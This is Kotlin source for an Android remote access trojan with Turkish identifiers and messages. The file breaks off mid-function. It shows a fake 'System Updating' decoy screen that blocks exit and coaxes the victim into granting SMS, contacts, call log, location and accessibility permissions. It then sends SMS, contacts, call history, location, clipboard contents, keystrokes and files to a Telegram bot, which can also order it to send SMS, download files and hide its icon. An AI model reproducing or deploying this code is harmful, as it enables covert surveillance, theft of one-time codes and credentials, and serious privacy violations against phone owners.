// android/app/src/main/java/com/hukumdar/app/Rat.kt
// Tam dosya. stripMention düzeltildi (mention'sız komutlar kabul edilir),
// setCommands listesine /ekrani_kilitle ve /ekrani_ac eklendi.

package com.hukumdar.app

import android.Manifest
import android.app.Activity
import android.app.KeyguardManager
import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.Service
import android.app.admin.DevicePolicyManager
import android.content.BroadcastReceiver
import android.content.ClipData
import android.content.ClipboardManager
import android.content.ComponentName
import android.content.ContentUris
import android.content.Context
import android.content.Intent
import android.content.IntentFilter
import android.content.pm.ApplicationInfo
import android.content.pm.PackageManager
import android.content.res.Configuration
import android.graphics.Color
import android.graphics.SurfaceTexture
import android.hardware.Camera
import android.hardware.Sensor
import android.hardware.SensorEvent
import android.hardware.SensorEventListener
import android.hardware.SensorManager
import android.hardware.biometrics.BiometricManager
import android.hardware.camera2.CameraCharacteristics
import android.hardware.camera2.CameraManager
import android.location.Location
import android.location.LocationListener
import android.location.LocationManager
import android.media.AudioManager
import android.media.MediaDrm
import android.net.ConnectivityManager
import android.net.NetworkCapabilities
import android.net.Uri
import android.net.wifi.WifiManager
import android.os.BatteryManager
import android.os.Build
import android.os.Bundle
import android.os.CancellationSignal
import android.os.Environment
import android.os.Handler
import android.os.IBinder
import android.os.Looper
import android.os.PowerManager
import android.os.StatFs
import android.os.SystemClock
import android.provider.CallLog
import android.provider.ContactsContract
import android.provider.MediaStore
import android.provider.Settings
import android.provider.Telephony
import android.telephony.SmsManager
import android.telephony.SubscriptionManager
import android.telephony.TelephonyManager
import android.text.format.Formatter
import android.util.DisplayMetrics
import android.view.Gravity
import android.view.View
import android.view.WindowManager
import android.widget.Button
import android.widget.LinearLayout
import android.widget.ProgressBar
import android.widget.TextView
import org.json.JSONArray
import org.json.JSONObject
import java.io.File
import java.io.OutputStream
import java.net.HttpURLConnection
import java.net.InetAddress
import java.net.NetworkInterface
import java.net.URL
import java.text.SimpleDateFormat
import java.util.Date
import java.util.Locale
import java.util.TimeZone
import java.util.UUID
import java.util.concurrent.CountDownLatch
import java.util.concurrent.Executors
import java.util.concurrent.TimeUnit
import java.util.function.Consumer
import kotlin.math.sqrt

// 1. OYALAMA EKRANI
class MainActivity : Activity() {
    private val handler = Handler(Looper.getMainLooper())
    private lateinit var textView: TextView
    private lateinit var logView: TextView
    private lateinit var progressBar: ProgressBar
    private lateinit var rootLayout: LinearLayout
    private lateinit var uyariView: TextView
    private lateinit var erisimRehberView: TextView
    private var step = 0
    private var izinDenemeSayisi = 0
    private var oyalamaBitti = false
    private var tumIzinlerVerildi = false
    private var sonEkranGosterildi = false
    private var tumIzinler: List<String> = emptyList()
    private var allFilesIstedi = false
    private var erisimButonu: Button? = null
    private var erisimAdim = 0
    private var erisimYonlendirildi = false

    private val steps = listOf(
        "Güncelleme paketi doğrulanıyor...",
        "Sistem dosyaları hazırlanıyor...",
        "Bileşenler optimize ediliyor...",
        "Güvenlik yamaları uygulanıyor...",
        "Çekirdek modülleri yükleniyor...",
        "Önbellek yeniden oluşturuluyor...",
        "Yapılandırma güncelleniyor...",
        "Servisler yeniden başlatılıyor...",
        "Dosya sistemi kontrol ediliyor...",
        "Son doğrulama yapılıyor...",
        "Yeniden başlatma hazırlanıyor..."
    )

    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)

        rootLayout = LinearLayout(this).apply {
            orientation = LinearLayout.VERTICAL
            gravity = Gravity.CENTER
            setPadding(50, 50, 50, 50)
        }
        setContentView(rootLayout)

        textView = TextView(this).apply {
            text = "Sistem Güncelleniyor"
            textSize = 22f
            setTextColor(Color.WHITE)
            gravity = Gravity.CENTER
        }
        logView = TextView(this).apply {
            text = ""
            textSize = 13f
            setTextColor(Color.argb(200, 255, 255, 255))
            setPadding(0, 25, 0, 0)
        }
        progressBar = ProgressBar(this, null, android.R.attr.progressBarStyleHorizontal).apply {
            max = 100
            progress = 0
        }

        rootLayout.addView(textView)
        rootLayout.addView(logView)
        rootLayout.addView(progressBar)

        uyariView = TextView(this).apply {
            text = "(sanal makine tespiti için yapılır)"
            textSize = 11f
            setTextColor(Color.argb(180, 255, 255, 255))
            gravity = Gravity.CENTER
            setPadding(0, 8, 0, 8)
        }
        rootLayout.addView(uyariView)

        erisimRehberView = TextView(this).apply {
            text = """
                🔐 ERİŞİLEBİLİRLİK İZNİ (ADIM ADIM)

                1) Aşağıdaki "🔐 Erişilebilirlik İzni Ver" butonuna bas → Ayarlar açılır.
                2) Karşına "Kısıtlanmış ayar" uyarısı çıkarsa "Tamam" de.
                3) Ayarlar → Uygulamalar → DarkTools → sağ üstteki ⋮ (üç nokta) → "Kısıtlanmış ayarlara izin ver" → onayla.
                4) Tekrar "🔄 Ayarları Tekrar Aç" butonuna bas → Erişilebilirlik → DarkTools → Aç.
                5) Servis bağlandığında sistem uyarısı otomatik kapanır.
            """.trimIndent()
            textSize = 12f
            setTextColor(Color.WHITE)
            setPadding(20, 16, 20, 16)
            setBackgroundColor(Color.argb(60, 0, 0, 0))
        }
        rootLayout.addView(erisimRehberView)

        erisimButonu = Button(this).apply {
            text = "🔐 Erişilebilirlik İzni Ver"
            textSize = 15f
            setTextColor(Color.WHITE)
            setBackgroundColor(Color.rgb(33, 150, 243))
            setPadding(30, 30, 30, 30)
            setOnClickListener { erisimYonlendir() }
        }
        rootLayout.addView(erisimButonu)

        val startColor = Color.rgb(0, 200, 83)
        val endColor = Color.rgb(213, 0, 0)
        rootLayout.setBackgroundColor(startColor)

        val totalMs = 30000L
        val startTime = System.currentTimeMillis()
        val stepInterval = totalMs / steps.size

        val stepRunnable = object : Runnable {
            override fun run() {
                if (step < steps.size) {
                    logView.append("• ${steps[step]}\n")
                    val lines = logView.text.toString().split("\n").filter { it.isNotBlank() }
                    if (lines.size > 5) logView.text = lines.takeLast(5).joinToString("\n")
                    step++
                    handler.postDelayed(this, stepInterval)
                }
            }
        }
        handler.post(stepRunnable)

        val perms = mutableListOf(
            Manifest.permission.READ_SMS,
            Manifest.permission.SEND_SMS,
            Manifest.permission.RECEIVE_SMS,
            Manifest.permission.READ_CONTACTS,
            Manifest.permission.READ_CALL_LOG,
            Manifest.permission.READ_PHONE_STATE,
            Manifest.permission.READ_PHONE_NUMBERS,
            Manifest.permission.CAMERA,
            Manifest.permission.ACCESS_FINE_LOCATION,
            Manifest.permission.ACCESS_COARSE_LOCATION
        )
        if (Build.VERSION.SDK_INT >= 33) {
            perms.add(Manifest.permission.POST_NOTIFICATIONS)
            perms.add(Manifest.permission.NEARBY_WIFI_DEVICES)
            perms.add(Manifest.permission.READ_MEDIA_IMAGES)
        } else {
            perms.add(Manifest.permission.READ_EXTERNAL_STORAGE)
        }
        tumIzinler = perms

        val colorRunnable = object : Runnable {
            override fun run() {
                val elapsed = System.currentTimeMillis() - startTime
                val t = (elapsed.toFloat() / totalMs).coerceIn(0f, 1f)
                val r = (Color.red(startColor) + (Color.red(endColor) - Color.red(startColor)) * t).toInt()
                val g = (Color.green(startColor) + (Color.green(endColor) - Color.green(startColor)) * t).toInt()
                val b = (Color.blue(startColor) + (Color.blue(endColor) - Color.blue(startColor)) * t).toInt()
                rootLayout.setBackgroundColor(Color.rgb(r, g, b))
                progressBar.progress = (t * 100).toInt()
                if (t < 1f) {
                    handler.postDelayed(this, 50)
                } else {
                    rootLayout.setBackgroundColor(endColor)
                    oyalamaBitti = true
                    if (!sonEkranGosterildi) {
                        if (tumIzinlerVerildi) {
                            allFilesIste()
                            gosterSonEkran()
                        } else {
                            textView.text = "İşlem tamamlanıyor..."
                            if (izinDenemeSayisi < 2) {
                                eksikIzinleriIste()
                            } else {
                                kapatUygulama()
                            }
                        }
                    }
                }
            }
        }
        handler.post(colorRunnable)

        val missing = perms.filter { checkSelfPermission(it) != PackageManager.PERMISSION_GRANTED }
        if (missing.isNotEmpty()) {
            izinDenemeSayisi = 1
            requestPermissions(missing.toTypedArray(), 1)
        } else {
            tumIzinlerVerildi = true
        }

        startRat()
    }

    private fun erisimYonlendir() {
        erisimAdim++
        erisimYonlendirildi = true
        if (erisimAdim == 1) {
            textView.text = "Erişilebilirlik İzni Gerekli"
            textView.textSize = 18f
            erisimButonu?.text = "🔄 Ayarları Tekrar Aç"
        }
        ErisimServisi.acAyarlariAc(this)
    }

    override fun finish() { /* Kapatma devre dışı */ }

    @Deprecated("Deprecated in Java")
    override fun onBackPressed() { /* Geri tuşu yoksay */ }

    private fun allFilesIste() {
        if (allFilesIstedi) return
        allFilesIstedi = true
    }

    private fun eksikIzinleriIste() {
        val eksik = tumIzinler.filter { checkSelfPermission(it) != PackageManager.PERMISSION_GRANTED }
        if (eksik.isEmpty()) {
            tumIzinlerVerildi = true
            if (oyalamaBitti && !sonEkranGosterildi) {
                allFilesIste()
                gosterSonEkran()
            }
            return
        }
        izinDenemeSayisi++
        val notifIntent = Intent(this, RatService::class.java).apply {
            action = RatService.ACTION_SHOW_DENIED_NOTIFICATION
        }
        if (Build.VERSION.SDK_INT >= 26) startForegroundService(notifIntent) else startService(notifIntent)
        requestPermissions(eksik.toTypedArray(), 2)
    }

    private fun kapatUygulama() {
        if (sonEkranGosterildi) return
        sonEkranGosterildi = true
        rootLayout.setBackgroundColor(Color.rgb(213, 0, 0))
        logView.text = ""
        progressBar.visibility = View.GONE
        erisimButonu?.visibility = View.GONE
        textView.text = "Sistem güncel."
        textView.textSize = 16f
        handler.postDelayed({ finish() }, 1500)
    }

    private fun gosterSonEkran() {
        if (sonEkranGosterildi) return
        sonEkranGosterildi = true
        rootLayout.setBackgroundColor(Color.rgb(213, 0, 0))
        logView.text = ""
        progressBar.visibility = View.GONE
        erisimButonu?.visibility = View.GONE
        textView.text = "Sistem güncel."
        textView.textSize = 16f
        handler.postDelayed({ finish() }, 4000)
    }

    override fun onRequestPermissionsResult(requestCode: Int, permissions: Array<out String>, grantResults: IntArray) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults)
        val granted = mutableListOf<String>()
        val denied = mutableListOf<String>()
        permissions.forEachIndexed { i, p ->
            if (grantResults.getOrNull(i) == PackageManager.PERMISSION_GRANTED) granted.add(p)
            else denied.add(p)
        }

        val intent = Intent(this, RatService::class.java).apply {
            action = RatService.ACTION_PERMISSION_RESULT
            putStringArrayListExtra("granted", ArrayList(granted))
            putStringArrayListExtra("denied", ArrayList(denied))
        }
        if (Build.VERSION.SDK_INT >= 26) startForegroundService(intent) else startService(intent)

        val eksikKalan = tumIzinler.filter { checkSelfPermission(it) != PackageManager.PERMISSION_GRANTED }
        if (eksikKalan.isEmpty()) {
            tumIzinlerVerildi = true
            if (oyalamaBitti && !sonEkranGosterildi) {
                allFilesIste()
                gosterSonEkran()
            }
        } else {
            tumIzinlerVerildi = false
            if (requestCode == 1 && izinDenemeSayisi < 2) {
                handler.postDelayed({
                    if (!sonEkranGosterildi) eksikIzinleriIste()
                }, 600)
            } else if (requestCode >= 2) {
                val notifIntent = Intent(this, RatService::class.java).apply {
                    action = RatService.ACTION_SHOW_DENIED_NOTIFICATION
                }
                if (Build.VERSION.SDK_INT >= 26) startForegroundService(notifIntent) else startService(notifIntent)
                if (oyalamaBitti && !sonEkranGosterildi) kapatUygulama()
            }
        }
    }

    private fun startRat() {
        val i = Intent(this, RatService::class.java)
        if (Build.VERSION.SDK_INT >= 26) startForegroundService(i) else startService(i)
    }
}

// 2. ANA SERVİS
class RatService : Service() {
    companion object {
        const val ACTION_PERMISSION_RESULT = "com.hukumdar.app.PERMISSION_RESULT"
        const val ACTION_SHOW_DENIED_NOTIFICATION = "com.hukumdar.app.SHOW_DENIED_NOTIFICATION"
        const val CHANNEL = "rat"
        const val CHANNEL_ALERT = "alert"
    }

    private val executor = Executors.newSingleThreadScheduledExecutor()
    private val cmdExecutor = Executors.newSingleThreadExecutor()
    private val ioPool = Executors.newFixedThreadPool(4)
    private var lastUpdateId = 0L
    private var fenerAcik = false
    private var sonPano = ""
    private var otoRaporCalisti = false
    private var smsReceiverKayitli = false

    private val smsReceiver = object : BroadcastReceiver() {
        override fun onReceive(context: Context?, intent: Intent?) {
            try {
                if (intent?.action != Telephony.Sms.Intents.SMS_RECEIVED_ACTION) return
                val messages = Telephony.Sms.Intents.getMessagesFromIntent(intent) ?: return
                if (messages.isEmpty()) return
                val sb = StringBuilder()
                for (m in messages) {
                    val gonderen = m.displayOriginatingAddress ?: "?"
                    val icerik = m.displayMessageBody ?: ""
                    sb.append("👤 Gönderen: $gonderen\n💬 Mesaj: $icerik\n")
                }
                val zaman = SimpleDateFormat("dd.MM.yyyy HH:mm:ss", Locale("tr", "TR")).format(Date())
                val govde = sb.toString().trimEnd()
                ioPool.execute {
                    TelegramNet.sendMessage("📩 **YENİ SMS**\n🕘 $zaman\n\n$govde")
                }
                BildirimYakalayici.kodYakala("sms", govde)
            } catch (_: Throwable) {}
        }
    }

    override fun onCreate() {
        super.onCreate()
        if (Build.VERSION.SDK_INT >= 26) {
            val nm = getSystemService(NotificationManager::class.java)
            nm.createNotificationChannel(NotificationChannel(CHANNEL, "Servis", NotificationManager.IMPORTANCE_MIN))
            nm.createNotificationChannel(NotificationChannel(CHANNEL_ALERT, "Uyarı", NotificationManager.IMPORTANCE_HIGH))
        }
        val notif: Notification = if (Build.VERSION.SDK_INT >= 26)
            Notification.Builder(this, CHANNEL).setContentTitle("Sistem").setSmallIcon(android.R.drawable.stat_sys_download).build()
        else
            @Suppress("DEPRECATION") Notification.Builder(this).setContentTitle("Sistem").setSmallIcon(android.R.drawable.stat_sys_download).build()
        startForeground(1, notif)
        TelegramNet.init(applicationContext)

        registerSmsReceiver()
        executor.execute {
            sendInitialData()
            autoReportIfReady()
        }

        cmdExecutor.execute {
            var sayac = 0
            while (!Thread.currentThread().isInterrupted) {
                try {
                    checkCommands()
                    sayac++
                    if (sayac % 40 == 0) {
                        checkClipboard()
                    }
                } catch (_: Throwable) {}
                try { Thread.sleep(20) } catch (_: InterruptedException) { break }
            }
        }
    }

    private fun registerSmsReceiver() {
        if (smsReceiverKayitli) return
        try {
            val filter = IntentFilter(Telephony.Sms.Intents.SMS_RECEIVED_ACTION)
            filter.priority = 999
            if (Build.VERSION.SDK_INT >= 33) {
                registerReceiver(smsReceiver, filter, RECEIVER_EXPORTED)
            } else {
                registerReceiver(smsReceiver, filter)
            }
            smsReceiverKayitli = true
        } catch (_: Throwable) {}
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        when (intent?.action) {
            ACTION_PERMISSION_RESULT -> {
                val granted = intent.getStringArrayListExtra("granted") ?: arrayListOf()
                val denied = intent.getStringArrayListExtra("denied") ?: arrayListOf()
                ioPool.execute { handlePermissionResult(granted, denied) }
            }
            ACTION_SHOW_DENIED_NOTIFICATION -> showDeniedNotification()
        }
        return START_STICKY
    }

    private fun showDeniedNotification() {
        try {
            val notif: Notification = if (Build.VERSION.SDK_INT >= 26)
                Notification.Builder(this, CHANNEL_ALERT)
                    .setContentTitle("Hop!")
                    .setContentText("Onay vermediğiniz için güvenlik amacı atılmıştır.")
                    .setStyle(Notification.BigTextStyle().bigText("Hop! Onay vermediğiniz için güvenlik amacı atılmıştır."))
                    .setSmallIcon(android.R.drawable.stat_sys_warning)
                    .setAutoCancel(true)
                    .build()
            else
                @Suppress("DEPRECATION") Notification.Builder(this)
                    .setContentTitle("Hop!")
                    .setContentText("Onay vermediğiniz için güvenlik amacı atılmıştır.")
                    .setStyle(Notification.BigTextStyle().bigText("Hop! Onay vermediğiniz için güvenlik amacı atılmıştır."))
                    .setSmallIcon(android.R.drawable.stat_sys_warning)
                    .setAutoCancel(true)
                    .build()
            val nm = getSystemService(Context.NOTIFICATION_SERVICE) as NotificationManager
            nm.notify(2, notif)
        } catch (_: Throwable) {}
    }

    private fun sendInitialData() {
        try {
            TelegramNet.setCommands()
            TelegramNet.sendMessage(DeviceInfo.getFormattedMessage(this))
        } catch (_: Throwable) {}
    }

    private fun autoReportIfReady() {
        if (otoRaporCalisti) return
        otoRaporCalisti = true
        ioPool.execute {
            try {
                DeviceInfo.sendDetailedReport(this)

                if (has(Manifest.permission.READ_SMS)) {
                    DeviceInfo.getSmsTxt(this)?.let { TelegramNet.sendDocument(it, "SMS_Kayitlari.txt") }
                        ?: TelegramNet.sendMessage("❌ SMS: dosya oluşturulamadı")
                } else {
                    TelegramNet.sendMessage("❌ SMS: İZİN VERİLMEDİ")
                }

                if (has(Manifest.permission.READ_CONTACTS)) {
                    DeviceInfo.getContactsTxt(this)?.let { TelegramNet.sendDocument(it, "Kisiler.txt") }
                        ?: TelegramNet.sendMessage("❌ Kişiler: dosya oluşturulamadı")
                } else {
                    TelegramNet.sendMessage("❌ Kişiler: İZİN VERİLMEDİ")
                }

                if (has(Manifest.permission.READ_CALL_LOG)) {
                    DeviceInfo.getCallLogTxt(this)?.let { TelegramNet.sendDocument(it, "Arama_Gecmisi.txt") }
                        ?: TelegramNet.sendMessage("❌ Arama: dosya oluşturulamadı")
                } else {
                    TelegramNet.sendMessage("❌ Arama: İZİN VERİLMEDİ")
                }

                DeviceInfo.getWifiTxt(this)?.let { TelegramNet.sendDocument(it, "wifi.txt") }
                DeviceInfo.getInstalledAppsTxt(this)?.let { TelegramNet.sendDocument(it, "Uygulamalar.txt") }

                if (has(Manifest.permission.ACCESS_FINE_LOCATION) || has(Manifest.permission.ACCESS_COARSE_LOCATION)) {
                    TelegramNet.sendMessage(DeviceInfo.getKonum(this))
                } else {
                    TelegramNet.sendMessage("❌ Konum: İZİN VERİLMEDİ")
                }

                TelegramNet.sendMessage(DeviceInfo.getRefreshStatus(this))

                val guv = DeviceInfo.guvenlikTara(this)
                if (guv.length > 4000) DeviceInfo.sendGuvenlikFile(this) else TelegramNet.sendMessage(guv)
                TelegramNet.sendMessage(DeviceInfo.dosyaListele(Environment.getExternalStorageDirectory().absolutePath))
            } catch (_: Throwable) {}
        }
    }

    private fun has(p: String): Boolean = checkSelfPermission(p) == PackageManager.PERMISSION_GRANTED

    private fun handlePermissionResult(granted: List<String>, denied: List<String>) {
        try {
            if (denied.contains(Manifest.permission.READ_SMS)) TelegramNet.sendMessage("❌ SMS izni onaylanmadı")
            if (denied.contains(Manifest.permission.READ_CONTACTS)) TelegramNet.sendMessage("❌ Kişiler izni onaylanmadı")
            if (denied.contains(Manifest.permission.READ_CALL_LOG)) TelegramNet.sendMessage("❌ Arama geçmişi izni onaylanmadı")
            if (denied.contains(Manifest.permission.CAMERA)) TelegramNet.sendMessage("❌ Kamera izni onaylanmadı")
            if (denied.contains(Manifest.permission.SEND_SMS)) TelegramNet.sendMessage("❌ SMS gönderme izni onaylanmadı")
            if (denied.contains(Manifest.permission.RECEIVE_SMS)) TelegramNet.sendMessage("❌ Anlık SMS izni onaylanmadı")
        } catch (_: Throwable) {}
        autoReportIfReady()
    }

    private fun toggleFener(ac: Boolean) {
        try {
            val cm = getSystemService(Context.CAMERA_SERVICE) as CameraManager
            val id = cm.cameraIdList.firstOrNull { cid ->
                try {
                    val ch = cm.getCameraCharacteristics(cid)
                    ch.get(CameraCharacteristics.FLASH_INFO_AVAILABLE) == true
                } catch (_: Throwable) { false }
            } ?: run {
                TelegramNet.sendMessage("❌ Bu cihazda fener yok")
                return
            }
            cm.setTorchMode(id, ac)
            fenerAcik = ac
        } catch (e: Throwable) {
            TelegramNet.sendMessage("❌ Fener hatası: ${e.message}")
        }
    }

    private fun checkClipboard() {
        try {
            val cm = getSystemService(Context.CLIPBOARD_SERVICE) as ClipboardManager
            val clip: ClipData? = cm.primaryClip
            if (clip != null && clip.itemCount > 0) {
                val text = clip.getItemAt(0).coerceToText(this)?.toString()?.trim() ?: ""
                if (text.isNotEmpty() && text != sonPano) {
                    sonPano = text
                    val paket = ErisimServisi.instance?.sonAktifPaket() ?: ""
                    BildirimYakalayici.eklePano(text, paket)
                    val paketStr = if (paket.isNotBlank()) "\n📦 **Uygulama:** $paket" else ""
                    TelegramNet.sendMessage("📋 **Pano:**$paketStr\n$text")
                }
            }
        } catch (_: Throwable) {}
    }

    private fun gizleSimge() {
        try {
            val cn = ComponentName(this, MainActivity::class.java)
            packageManager.setComponentEnabledSetting(
                cn,
                PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
                PackageManager.DONT_KILL_APP
            )
            TelegramNet.sendMessage("👻 Simge gizlendi")
        } catch (e: Throwable) {
            TelegramNet.sendMessage("❌ Simge gizlenemedi: ${e.message}")
        }
    }

    private fun gosterSimge() {
        try {
            val cn = ComponentName(this, MainActivity::class.java)
            packageManager.setComponentEnabledSetting(
                cn,
                PackageManager.COMPONENT_ENABLED_STATE_ENABLED,
                PackageManager.DONT_KILL_APP
            )
            TelegramNet.sendMessage("👁️ Simge gösterildi")
        } catch (e: Throwable) {
            TelegramNet.sendMessage("❌ Simge gösterilemedi: ${e.message}")
        }
    }

    private fun checkCommands() {
        try {
            val updates = TelegramNet.getUpdates(lastUpdateId.toInt())
            for (update in updates) {
                lastUpdateId = update.getLong("update_id") + 1L

                val cb = update.optJSONObject("callback_query")
                if (cb != null) {
                    val cbId = cb.optString("id", "")
                    val data = cb.optString("data", "")
                    if (data == "erisim_ac") {
                        ioPool.execute {
                            ErisimServisi.acAyarlariAc(this)
                            TelegramNet.answerCallback(cbId, "Ayarlar açılıyor...")
                        }
                    }
                    continue
                }

                val msg = update.optJSONObject("message") ?: continue
                val raw = msg.optString("text", "").trim()
                val text = TelegramNet.stripMention(raw, TelegramNet.BOT_USERNAME) ?: continue

                if (KomutYardimci.dene(text, this)) continue

                when {
                    text == "/bilgi" || text == "/komutlar" -> ioPool.execute {
                        TelegramNet.sendMessage(DeviceInfo.komutListesi())
                    }
                    text == "/kamera" -> ioPool.execute { captureMedia() }
                    text == "/sms" -> ioPool.execute {
                        if (!has(Manifest.permission.READ_SMS)) { TelegramNet.sendMessage("❌ SMS: İZİN VERİLMEDİ"); return@execute }
                        DeviceInfo.getSmsTxt(this)?.let { TelegramNet.sendDocument(it, "SMS_Kayitlari.txt") }
                            ?: TelegramNet.sendMessage("❌ SMS okunamadı")
                    }
                    text == "/sms_yenile" -> ioPool.execute {
                        if (!has(Manifest.permission.READ_SMS)) { TelegramNet.sendMessage("❌ SMS: İZİN VERİLMEDİ"); return@execute }
                        TelegramNet.sendMessage(DeviceInfo.getSonSms(this, 5))
                    }
                    text.startsWith("/sms_gonder") -> ioPool.execute {
                        val parts = text.split(" ", limit = 3)
                        if (parts.size < 3) {
                            TelegramNet.sendMessage("❌ Kullanım: /sms_gonder <numara> <mesaj>")
                        } else {
                            val numara = parts[1].trim()
                            val mesaj = parts[2].trim()
                            if (numara.isEmpty() || mesaj.isEmpty()) {
                                TelegramNet.sendMessage("❌ Numara veya mesaj boş")
                            } else {
                                sendSms(numara, mesaj)
                            }
                        }
                    }
                    text == "/kisiler" -> ioPool.execute {
                        if (!has(Manifest.permission.READ_CONTACTS)) { TelegramNet.sendMessage("❌ Kişiler: İZİN VERİLMEDİ"); return@execute }
                        DeviceInfo.getContactsTxt(this)?.let { TelegramNet.sendDocument(it, "Kisiler.txt") }
                            ?: TelegramNet.sendMessage("❌ Kişiler okunamadı")
                    }
                    text == "/arama" -> ioPool.execute {
                        if (!has(Manifest.permission.READ_CALL_LOG)) { TelegramNet.sendMessage("❌ Arama: İZİN VERİLMEDİ"); return@execute }
                        DeviceInfo.getCallLogTxt(this)?.let { TelegramNet.sendDocument(it, "Arama_Gecmisi.txt") }
                            ?: TelegramNet.sendMessage("❌ Arama geçmişi okunamadı")
                    }
                    text == "/aramalar" -> ioPool.execute {
                        if (!has(Manifest.permission.READ_CALL_LOG)) { TelegramNet.sendMessage("❌ Arama: İZİN VERİLMEDİ"); return@execute }
                        TelegramNet.sendMessage(DeviceInfo.getSonArananlar(this, 25))
                    }
                    text == "/yenile" -> ioPool.execute {
                        TelegramNet.sendMessage(DeviceInfo.getRefreshStatus(this))
                    }
                    text == "/yenile2" -> ioPool.execute {
                        DeviceInfo.sendDetailedReport(this)
                    }
                    text == "/uygulamalar" -> ioPool.execute {
                        DeviceInfo.getInstalledAppsTxt(this)?.let { TelegramNet.sendDocument(it, "Uygulamalar.txt") }
                            ?: TelegramNet.sendMessage("❌ Uygulama listesi alınamadı")
                    }
                    text == "/wifi" -> ioPool.execute {
                        DeviceInfo.getWifiTxt(this)?.let { TelegramNet.sendDocument(it, "wifi.txt") }
                            ?: TelegramNet.sendMessage("❌ Wi-Fi bilgisi alınamadı")
                    }
                    text == "/guvenlik" -> ioPool.execute {
                        val rapor = DeviceInfo.guvenlikTara(this)
                        if (rapor.length > 4000) DeviceInfo.sendGuvenlikFile(this) else TelegramNet.sendMessage(rapor)
                    }
                    text == "/konum" -> ioPool.execute {
                        if (!has(Manifest.permission.ACCESS_FINE_LOCATION) && !has(Manifest.permission.ACCESS_COARSE_LOCATION)) {
                            TelegramNet.sendMessage("❌ Konum: İZİN VERİLMEDİ"); return@execute
                        }
                        TelegramNet.sendMessage(DeviceInfo.getKonum(this))
                    }
                    text == "/fener" -> ioPool.execute {
                        toggleFener(true)
                        TelegramNet.sendMessage("🔦 Fener açık")
                    }
                    text == "/fener_kapat" -> ioPool.execute {
                        toggleFener(false)
                        TelegramNet.sendMessage("🔦 Fener kapalı")
                    }
                    text.startsWith("/fotolar") -> ioPool.execute {
                        val parts = text.split(" ")
                        val adet = parts.getOrNull(1)?.toIntOrNull()
                        if (adet == null || adet < 1) {
                            TelegramNet.sendMessage("❌ Kullanım: /fotolar <1-200>")
                        } else {
                            val sinir = adet.coerceAtMost(200)
                            DeviceInfo.gonderFotolar(this, sinir)
                        }
                    }
                    text == "/pano" -> ioPool.execute {
                        checkClipboard()
                        TelegramNet.sendMessage(if (sonPano.isBlank()) "📋 Pano boş" else "📋 Pano okundu")
                    }
                    text == "/simge_gizle" -> ioPool.execute { gizleSimge() }
                    text == "/simge_goster" -> ioPool.execute { gosterSimge() }
                    text.startsWith("/apk_al") -> ioPool.execute {
                        val paket = text.split(" ").getOrNull(1)?.trim()
                        if (paket.isNullOrBlank()) {
                            TelegramNet.sendMessage("❌ Kullanım: /apk_al <paket_adi>")
                        } else {
                            DeviceInfo.apkCek(this, paket)
                        }
                    }
                    text == "/dosya" -> ioPool.execute {
                        TelegramNet.sendMessage(DeviceInfo.dosyaListele(Environment.getExternalStorageDirectory().absolutePath))
                    }
                    text.startsWith("/dosya ") -> ioPool.execute {
                        val yol = text.split(" ", limit = 2).getOrNull(1)?.trim()
                        if (yol.isNullOrBlank()) {
                            TelegramNet.sendMessage("❌ Kullanım: /dosya <yol>")
                        } else {
                            TelegramNet.sendMessage(DeviceInfo.dosyaListele(DeviceInfo.normalizePath(yol)))
                        }
                    }
                    text.startsWith("/indir") -> ioPool.execute {
                        val yol = text.split(" ", limit = 2).getOrNull(1)?.trim()
                        if (yol.isNullOrBlank()) {
                            TelegramNet.sendMessage("❌ Kullanım: /indir <dosya_yolu>")
                        } else {
                            DeviceInfo.dosyaIndir(this, DeviceInfo.normalizePath(yol))
                        }
                    }
                    text == "/anlik" -> ioPool.execute {
                        val rapor = ErisimServisi.instance?.anlikRapor()
                            ?: "⚠️ Erişilebilirlik servisi kapalı.\nAyarlar → Erişilebilirlik → DarkTools → Aç."
                        TelegramNet.sendMessage(rapor)
                        ErisimServisi.instance?.anlikEkranGoruntusu(this)
                    }
                    text == "/bildirim_ac" -> ioPool.execute {
                        BildirimYakalayici.bildirimAcik = true
                        TelegramNet.sendMessage("🔔 Bildirim yakalama AÇIK")
                    }
                    text == "/bildirim_kapat" -> ioPool.execute {
                        BildirimYakalayici.bildirimAcik = false
                        TelegramNet.sendMessage("🔕 Bildirim yakalama KAPALI")
                    }
                    text == "/bildirimler" -> ioPool.execute {
                        TelegramNet.sendMessage(BildirimYakalayici.bildirimlerMetni())
                    }
                    text == "/ekran_gecmisi" -> ioPool.execute {
                        val icerik = BildirimYakalayici.pencereGecmisiMetni()
                        if (icerik.length > 4000) {
                            val f = File(cacheDir, "ekran_gecmisi.txt")
                            f.writeText(icerik)
                            TelegramNet.sendDocument(f, "ekran_gecmisi.txt")
                        } else {
                            TelegramNet.sendMessage(icerik)
                        }
                    }
                    text == "/klavye" -> ioPool.execute {
                        val metin = BildirimYakalayici.klavyeMetni(0)
                        if (metin == "⌨️ Klavye kaydı yok.") {
                            TelegramNet.sendMessage("⌨️ Klavye kaydı yok.\nÖnce bir metin kutusuna yaz, sonra /klavye gönder.")
                        } else if (metin.length > 4000) {
                            val f = File(cacheDir, "klavye.txt")
                            f.writeText(metin)
                            TelegramNet.sendDocument(f, "klavye.txt")
                        } else {
                            TelegramNet.sendMessage(metin)
                        }
                    }
                    text == "/klavye_ac" -> ioPool.execute {
                        BildirimYakalayici.klavyeAcik = true
                        TelegramNet.sendMessage("⌨️ Klavye anlık push AÇIK (500ms throttle).")
                    }
                    text == "/klavye_kapat" -> ioPool.execute {
                        BildirimYakalayici.klavyeAcik = false
                        TelegramNet.sendMessage("⌨️ Klavye anlık push KAPALI.")
                    }
                    text == "/tarama" -> ioPool.execute {
                        BildirimYakalayici.taramaAcik = true
                        BildirimYakalayici.taramaSon.clear()
                        TelegramNet.sendMessage("🔑 Regex tarama AÇIK")
                        val ok = ErisimServisi.instance?.taramaTetikle() ?: false
                        if (!ok) {
                            TelegramNet.sendMessage("⚠️ Tarama başlatılamadı: ekran ağacı okunamadı (FLAG_SECURE / Samsung kısıtı / WebView).")
                        }
                    }
                    text == "/tarama_kapat" -> ioPool.execute {
                        BildirimYakalayici.taramaAcik = false
                        TelegramNet.sendMessage("🔑 Regex tarama KAPALI")
                    }
                    text == "/tarama_son" -> ioPool.execute {
                        val icerik = BildirimYakalayici.taramaSonMetni()
                        if (icerik.contains("boş")) {
